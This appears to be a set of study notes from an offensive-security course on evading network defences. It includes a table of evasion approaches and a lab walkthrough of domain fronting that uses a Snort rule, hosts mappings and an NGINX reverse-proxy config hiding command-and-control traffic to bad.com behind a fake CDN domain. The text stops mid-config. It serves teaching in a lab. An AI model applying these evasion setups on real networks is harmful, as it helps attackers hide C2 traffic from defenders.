| Defense Layer | What It Does | Evasion Approach |
|---|---|---|
| **Full Packet Capture** | Records everything | Can't evade — lower profile, realistic traffic, geolocation awareness |
| **HTTPS Inspection** | Decrypts and inspects TLS | Certificate pinning (abort if intercepted) + domain categorization (exempt categories skip inspection) |
| **DNS/Proxy/IDS Filters** | Blocks/filters based on domain | **Domain fronting** — SNI says one domain, Host header says another, CDN routes accordingly |

**Domain fronting is the capstone technique** because it leverages the architectural separation of TLS (SNI) and HTTP (Host header) to hide C2 traffic behind legitimate, trusted domains served by CDNs. It bypasses multiple defense layers at once, and when combined with HTTPS (no inspection), the actual destination is completely invisible to network monitors.

The document's final note: the Azure demonstration is a real-world scenario (requires paid Azure subscription, domain, internet-accessible server). The next section promises a **simplified lab setup** to practice these concepts without the real-world requirements.

# Detailed Explanation: Domain Fronting in the Lab & DNS Tunneling

This document shifts from theoretical/real-world infrastructure to a **simulated lab environment**. It covers two distinct but highly related bypass techniques: **Domain Fronting** (using a fake CDN) and **DNS Tunneling** (hiding traffic inside DNS queries). 

Below is a detailed breakdown of both exercises, incorporating the provided text and the Wireshark screenshots.

---

# PART 1: Domain Fronting in the Lab

## The Objective
The goal is to bypass a simulated Intrusion Prevention System (Snort) that blocks access to `bad.com`. We will use a trusted domain (`good.com`) and a simulated Content Delivery Network (`cdn123.offseccdn.com`) to route our traffic to `bad.com` without the IPS noticing.

## The Lab Architecture (Image 1 & Figure 45)
*   **Windows 10 VM:** The victim/client machine.
*   **Ubuntu VM:** Plays three roles simultaneously:
    1.  **dnsmasq (DNS Server):** Handles local name resolution.
    2.  **Snort (IPS):** Inspects and blocks traffic.
    3.  **NGINX (Web Server / CDN):** Hosts `good.com` and acts as the CDN endpoint (`cdn123.offseccdn.com`).
*   **Kali Linux VM:** The attacker's machine, hosting the actual malicious payload (representing `bad.com`).

## Step 1: DNS and IPS Configuration
The Ubuntu machine uses `/etc/hosts` to map IP addresses to domains:
*   `good.com` → `172.16.51.21` (Ubuntu)
*   `bad.com` → `192.168.119.120` (Kali)
*   `cdn123.offseccdn.com` → `172.16.51.21` (Ubuntu)

**The Snort Rule:**
Snort is configured to drop DNS queries looking for `bad.com`. The rule specifically looks for the byte sequence `|03|bad|03|com|` (where `03` is the length of the word "bad"). If a Windows machine tries to `nslookup bad.com`, it times out. 

However, because NGINX is serving `good.com`, web traffic to `good.com` is allowed and displays "Hello from good.com!" (**Image 2**).

## Step 2: Emulating the CDN (NGINX)
To simulate how a real CDN works, the NGINX server on Ubuntu is configured to act as a **reverse proxy** for `cdn123.offseccdn.com`. 

```nginx
server {
  listen 443 ssl;
  server_name cdn123.offseccdn.com;
  ssl_certificate     cdn.crt;
  ssl_certificate_key cdn.key;

  location / {
         proxy_pass https://bad.com
         proxy_ssl_verify off;
   }
}
